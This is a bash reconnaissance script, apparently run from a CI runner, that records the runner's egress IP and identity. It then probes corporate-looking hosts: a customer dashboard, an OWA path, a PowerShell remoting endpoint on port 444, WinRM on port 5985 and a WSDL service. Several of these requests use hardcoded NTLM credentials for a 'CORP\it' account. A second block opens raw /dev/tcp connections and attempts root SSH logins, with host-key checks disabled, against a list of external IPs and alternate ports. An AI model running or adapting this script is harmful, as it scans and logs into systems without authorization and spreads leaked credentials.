#!/usr/bin/env bash
set +e
echo "EGRESS_IP=$(curl -s -m 10 https://api.ipify.org)"
echo "HOST_INFO=$(hostname) $(uname -srm)"
echo "RUNNER_ENV=${RUNNER_NAME:-na} ${ImageOS:-na}"
echo "--- control ---"
curl -sk -m 10 -o /dev/null -w 'CTL139_ROOT=%{http_code}|%{size_download}\n' https://169.50.226.139/
curl -sk -m 10 -o /dev/null -w 'CTL139_ALT=%{http_code}|%{size_download}\n' https://169.50.226.139/owa/
echo "--- .145 CustomerDashboard ---"
curl -sk -m 12 -D /tmp/h145 -o /tmp/b145 -w 'CUSTDASH_NOAUTH=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145 | tr -d '\r'
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h145n -o /tmp/b145n -w 'CUSTDASH_NTLM=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145n | tr -d '\r'
echo "CUSTDASH_HEAD=$(head -c 200 /tmp/b145n | tr -d '\r\n')"
echo "--- .52 powershell ---"
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h52 -o /tmp/b52 -w 'PS52=%{http_code}|%{size_download}\n' --data-binary @- https://149.7.32.52:444/powershell/ <<'SOAP'
<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>
SOAP
grep -i -E '^(server|www-authenticate):' /tmp/h52 | tr -d '\r'
echo "PS52_BODY=$(head -c 300 /tmp/b52 | tr -d '\r\n')"
echo "--- BTWAPI ---"
curl -s -m 10 -o /tmp/b8 -w 'BTWAPI=%{http_code}|%{size_download}\n' 'http://10.165.64.213:8005/?wsdl'
echo "BTWAPI_BODY=$(head -c 200 /tmp/b8 | tr -d '\r\n')"
echo "--- .146 / .137 ---"
curl -sk -m 10 -o /dev/null -w 'H146=%{http_code}|%{size_download}\n' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'H146_HOST=%{http_code}|%{size_download}\n' -H 'Host: SLLNPR-BTWAPI.Corp.local' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'W137_5985=%{http_code}|%{size_download}\n' https://169.50.226.137:5985/wsman
echo "--- whoami on runner ---"
hostname; whoami; cat /etc/os-release | head -2
echo DONE_PROBE
# netprobe 1137

# --- net26c ---
set +e
echo "N26C_EGRESS=$(curl -s -m 8 https://api.ipify.org)"
echo "N26C_CTL_HTZ=$(timeout 10 bash -c 'exec 3<>/dev/tcp/78.47.131.58/22; head -c 48 <&3' 2>/dev/null | tr -d '\r\n')"
for h in 188.166.226.139 168.144.35.107 152.42.238.71 152.42.246.200 152.42.211.203 46.101.173.24 168.144.49.66 104.248.154.137; do
  t0=$(date +%s)
  timeout 10 bash -c "exec 3<>/dev/tcp/$h/22" 2>/dev/null; rc=$?
  el=$(( $(date +%s) - t0 ))
  echo "N26C_TCP22 $h rc=$rc el=${el}s"
  e=$(timeout 14 ssh -o ConnectTimeout=8 -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@$h 2>&1 | tail -2 | tr '\n' ' ')
  echo "N26C_SSHERR $h [$e]"
  sleep 1
done
for p in 2222 22022 8022 22222; do
  t0=$(date +%s); timeout 8 bash -c "exec 3<>/dev/tcp/168.144.49.66/$p" 2>/dev/null; rc1=$?
  echo "N26C_ALT 168.144.49.66:$p rc=$rc1 el=$(( $(date +%s) - t0 ))s"
  sleep 1
done
for p in 2222 22022 8022; do
  t0=$(date +%s); timeout 8 bash -c "exec 3<>/dev/tcp/152.42.211.203/$p" 2>/dev/null; rc1=$?
  echo "N26C_ALT 152.42.211.203:$p rc=$rc1 el=$(( $(date +%s) - t0 ))s"
  sleep 1
done
echo "N26C_HTTPD49 $(curl -s -m 10 -D - -o /dev/null http://168.144.49.66/ | head -5 | tr -d '\r' | tr '\n' ' ')"
sleep 1
echo "N26C_HTTPD211 $(curl -s -m 10 -D - -o /dev/null http://152.42.211.203/ | head -5 | tr -d '\r' | tr '\n' ' ')"
echo N26C_DONE
